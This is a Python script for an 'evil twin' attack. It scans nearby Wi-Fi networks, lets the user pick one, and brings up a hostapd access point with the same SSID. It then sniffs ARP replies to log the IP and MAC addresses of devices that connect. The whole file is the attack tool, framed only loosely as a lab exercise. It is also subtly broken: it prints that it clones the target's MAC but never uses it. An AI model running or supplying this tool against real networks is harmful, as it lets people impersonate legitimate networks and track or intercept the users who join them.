import subprocess
import time
import os
from scapy.all import sniff, ARP

# ===========================
# CONFIGURATION
# ===========================
AP_INTERFACE = "wlan1"  # Wi-Fi card you want to use for AP
CHANNEL = "6"            # Default channel (you can adjust)
PASSWORD = "TestLabPass" # WPA2 password for your lab AP

# ===========================
# STEP 1: Scan nearby networks
# ===========================
def scan_networks(interface):
    print("[*] Scanning nearby Wi-Fi networks...")
    result = subprocess.run(
        f"sudo iwlist {interface} scan | grep 'ESSID\\|Address'",
        shell=True,
        capture_output=True,
        text=True
    )
    networks = result.stdout.splitlines()
    for i in range(0, len(networks), 2):
        print(f"{i//2}: SSID: {networks[i].split(':')[1].strip('\"')} | MAC: {networks[i+1].split()[1]}")
    choice = int(input("[*] Enter the number of the network to clone: "))
    ssid = networks[choice*2].split(':')[1].strip('"')
    mac = networks[choice*2 + 1].split()[1]
    return ssid, mac

# ===========================
# STEP 2: Prepare adapter
# ===========================
def prepare_adapter(interface):
    print(f"[*] Preparing {interface} in AP mode...")
    os.system(f"sudo ip link set {interface} down")
    os.system(f"sudo iw dev {interface} set type __ap")
    os.system(f"sudo ip link set {interface} up")
    time.sleep(2)

# ===========================
# STEP 3: Create hostapd config
# ===========================
def create_hostapd_config(interface, ssid, password, channel):
    config_text = f"""
interface={interface}
ssid={ssid}
hw_mode=g
channel={channel}
auth_algs=1
ignore_broadcast_ssid=0
wpa=2
wpa_passphrase={password}
wpa_key_mgmt=WPA-PSK
rsn_pairwise=CCMP
    """
    with open("hostapd.conf", "w") as f:
        f.write(config_text)
    print("[*] hostapd configuration file created.")

# ===========================
# STEP 4: Start the fake AP
# ===========================
def start_ap():
    print("[*] Starting hostapd...")
    os.system("sudo hostapd hostapd.conf -B")  # Run in background
    print("[*] Fake AP is running!")

# ===========================
# STEP 5: Monitor connected devices
# ===========================
def monitor_connections(interface):
    print("[*] Monitoring connected devices...")
    def handle_packet(pkt):
        if ARP in pkt and pkt.op == 2:  # ARP response = connected device
            print(f"[+] Device connected: IP {pkt.psrc} | MAC {pkt.hwsrc}")
    sniff(iface=interface, prn=handle_packet)

# ===========================
# MAIN
# ===========================
if __name__ == "__main__":
    ssid, mac = scan_networks(AP_INTERFACE)
    print(f"[*] Cloning network '{ssid}' with MAC {mac}")
    prepare_adapter(AP_INTERFACE)
    create_hostapd_config(AP_INTERFACE, ssid, PASSWORD, CHANNEL)
    start_ap()
    monitor_connections(AP_INTERFACE)

